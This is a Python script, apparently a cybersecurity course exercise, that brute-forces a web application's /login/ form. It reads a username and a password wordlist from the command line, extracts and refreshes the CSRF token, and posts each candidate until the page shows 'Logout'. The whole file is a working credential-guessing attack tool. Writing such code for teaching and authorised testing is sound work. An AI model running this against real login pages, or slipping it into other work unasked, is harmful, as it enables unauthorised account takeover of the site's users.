import sys
import requests
import bs4 as bs

def extract_token(response):
	soup = bs.BeautifulSoup(response.text, 'html.parser')
	for i in soup.form.findChildren('input'):
		if i.get('name') == 'csrfmiddlewaretoken':
			return i.get('value')
	return None
	

def isloggedin(response):
	soup = bs.BeautifulSoup(response.text, 'html.parser')
	return 'Logout' in response.text


def test_password(address, username, candidates):
	if not address.startswith('http'):
		address = 'http://' + address

	url = address + '/login/'

	session = requests.Session()
	response = session.get(url)
	token = extract_token(response)

	for password in candidates:
		data = {
			'csrfmiddlewaretoken': token,
			'username': username,
			'password': password,
		}
        
		response = session.post(url, data=data)

		if isloggedin(response):
			print('success, password:')
			return password
		else:
			print('no success')
			
		new_token = extract_token(response)
		if new_token:
			token = new_token

	return None



def main(argv):
	address = sys.argv[1]
	username = sys.argv[2]
	fname = sys.argv[3]
	candidates = [p.strip() for p in open(fname)]
	print(test_password(address, username, candidates))


# This makes sure the main function is not called immediatedly
# when TMC imports this module
if __name__ == "__main__": 
	if len(sys.argv) != 4:
		print('usage: python %s address filename' % sys.argv[0])
	else:
		main(sys.argv)
